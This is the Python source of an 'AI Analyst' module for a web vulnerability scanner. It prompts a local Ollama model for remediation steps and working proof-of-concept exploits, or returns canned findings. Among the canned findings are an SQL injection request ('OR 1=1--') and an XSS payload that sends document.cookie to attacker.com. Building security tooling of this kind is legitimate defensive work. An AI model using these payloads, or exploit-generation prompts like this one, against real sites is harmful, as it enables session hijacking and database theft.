import datetime
import json
import requests
from core.utils import logger

class AIAnalyst:
    """
    Simulates an AI Security Analyst that interprets raw vulnerability data,
    or uses a real Large Language Model if Ollama local AI is enabled.
    """
    def __init__(self, use_ollama=False):
        self.use_ollama = use_ollama
        self.ollama_url = "http://localhost:11434/api/chat"
        self.model = "mistral"

    def analyze(self, results):
        target = results.get("target", "Unknown")
        vulns = results.get("vulnerabilities", [])
        recon = results.get("recon", [])
        technologies = results.get("technologies", [])

        # Try real AI if configured
        if self.use_ollama:
            try:
                return self._analyze_with_llm(target, vulns, recon, technologies)
            except requests.exceptions.ConnectionError:
                logger.error(f"Failed to connect to Ollama at {self.ollama_url}. Is the service running? Falling back to simulated analysis.")
            except Exception as e:
                import traceback
                logger.error(f"Ollama local analysis failed, gracefully falling back to simulated analysis: {e}")
                logger.debug(traceback.format_exc())
                
        # Fallback to simulated analysis
        return self._simulate_analysis(target, vulns, recon)

    def _analyze_with_llm(self, target, vulns, recon, technologies):
        logger.info(f"[*] Generating real-time, risk-driven solutions and exploits using local Ollama ({self.model})...")
        
        system_prompt = (
            "You are an expert offensive security and devsecops AI Analyst. "
            "You are given raw vulnerability, reconnaissance, and technology stack data from a web vulnerability scan. "
            "Your job is to analyze this data in real-time, consider the exact risk levels against the specific technology stack, "
            "and formulate highly tailored, step-by-step mitigation strategies and best practices for the exact stack discovered. "
            "Look for chained attack scenarios where multiple vulnerabilities combined lead to critical risk. "
            "You MUST return your response as a strict JSON array of objects. Do not include markdown formatting or backticks around the JSON. "
            "Each object must have exactly four keys: 'title', 'observation', 'action', and 'poc'.\n"
            "- 'title': A short, punchy name for the insight.\n"
            "- 'observation': Evaluation of the specific vulnerability/chain and its risk level within the context of the exact tech stack.\n"
            "- 'action': A real-time, highly tailored, step-by-step remediation strategy for the developers.\n"
            "- 'poc': A working Proof-of-Concept script (Python, Bash, or raw HTTP request) demonstrating how the vulnerability could be exploited. If a PoC doesn't make sense for the finding, return an empty string. Do not wrap it in markdown codeblocks like ```python, just return the raw string."
        )

        user_content = json.dumps({
            "target": target,
            "technologies_found": technologies,
            "recon_data": recon,
            "vulnerabilities": vulns
        }, indent=2)
        
        payload = {
            "model": self.model,
            "messages": [
                {"role": "system", "content": system_prompt},
                {"role": "user", "content": f"Analyze the following scan results and provide JSON output:\n\n{user_content}"}
            ],
            "stream": False,
            "options": {
                "temperature": 0.3
            }
        }
        
        response = requests.post(self.ollama_url, json=payload, timeout=120)
        response.raise_for_status()
        
        response_data = response.json()
        content = response_data.get("message", {}).get("content", "").strip()
        
        # Strip potential markdown formatting if the LLM didn't completely follow instructions
        if content.startswith("```json"):
            content = content[7:]
        if content.startswith("```"):
            content = content[3:]
        if content.endswith("```"):
            content = content[:-3]
            
        content = content.strip()
        
        try:
            parsed_json = json.loads(content)
            if isinstance(parsed_json, list):
                # Ensure the poc key exists defensively
                for item in parsed_json:
                    if 'poc' not in item:
                        item['poc'] = ""
                return parsed_json
            else:
                raise ValueError("Response is not a JSON array")
        except json.JSONDecodeError as e:
            logger.error(f"Failed to parse Ollama JSON response: {e}\nRaw content:\n{content}")
            raise e

    def _simulate_analysis(self, target, vulns, recon):
        # Simulated AI Insight Generation
        insights = []
        
        if not vulns:
            insights.append({
                "title": "Clean Surface Analysis",
                "observation": f"No high-severity vulnerabilities were found on {target}. However, reconnaissance suggests active services that should be monitored.",
                "action": "Perform a deeper manual audit of authentication endpoints.",
                "poc": ""
            })
            return insights

        # Logic for path chaining
        has_sqli = any("SQL Injection" in v.get("type", "") for v in vulns)
        has_xss = any("XSS" in v.get("type", "") for v in vulns)
        has_disclosure = any("Header" in v.get("type", "") for v in vulns)

        if has_sqli:
            insights.append({
                "title": "Critical Data Breach Path",
                "observation": "SQL Injection found. An attacker can likely bypass authentication and dump the entire user database.",
                "action": "Immediate focus on database user permissions and input sanitization.",
                "poc": "import requests\nurl = '" + target + "?id=1\\' OR 1=1--'\nprint(requests.get(url).text)"
            })

        if has_sqli and has_disclosure:
            insights.append({
                "title": "Chained Attack Scenario",
                "observation": "Server headers reveal specific versions that, combined with SQLi, allow for targeted version-specific exploit attempts.",
                "action": "Patch the web server immediately to hide version info and fix the SQLi.",
                "poc": ""
            })

        if has_xss:
            insights.append({
                "title": "Session Hijack Risk",
                "observation": "XSS vulnerabilities allow for stealing session cookies. If administrative users are targeted, this leads to full account takeover.",
                "action": "Implement HttpOnly and Secure flags for all sensitive cookies.",
                "poc": "<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>"
            })

        # CSRF Pattern Detection
        csrf_vulns = [v for v in vulns if "CSRF" in v.get("type", "")]
        if len(csrf_vulns) > 1:
            insights.append({
                "title": "Mass CSRF Vulnerability Chain",
                "observation": f"The tool detected {len(csrf_vulns)} forms without CSRF protection. This suggests a systemic failure in the application's state-change security logic.",
                "action": "Implement a global Anti-CSRF middleware (e.g., CSRF tokens or SameSite=Strict cookies) rather than patching individual forms.",
                "poc": ""
            })
        elif len(csrf_vulns) == 1:
            insights.append({
                "title": "Unauthorized Action Execution",
                "observation": "A critical form (e.g., Search, Payment, or User Settings) is missing CSRF protection, allowing attackers to force actions on behalf of users.",
                "action": "Add unique, cryptographically strong tokens to all POST/PUT requests.",
                "poc": ""
            })

        return insights
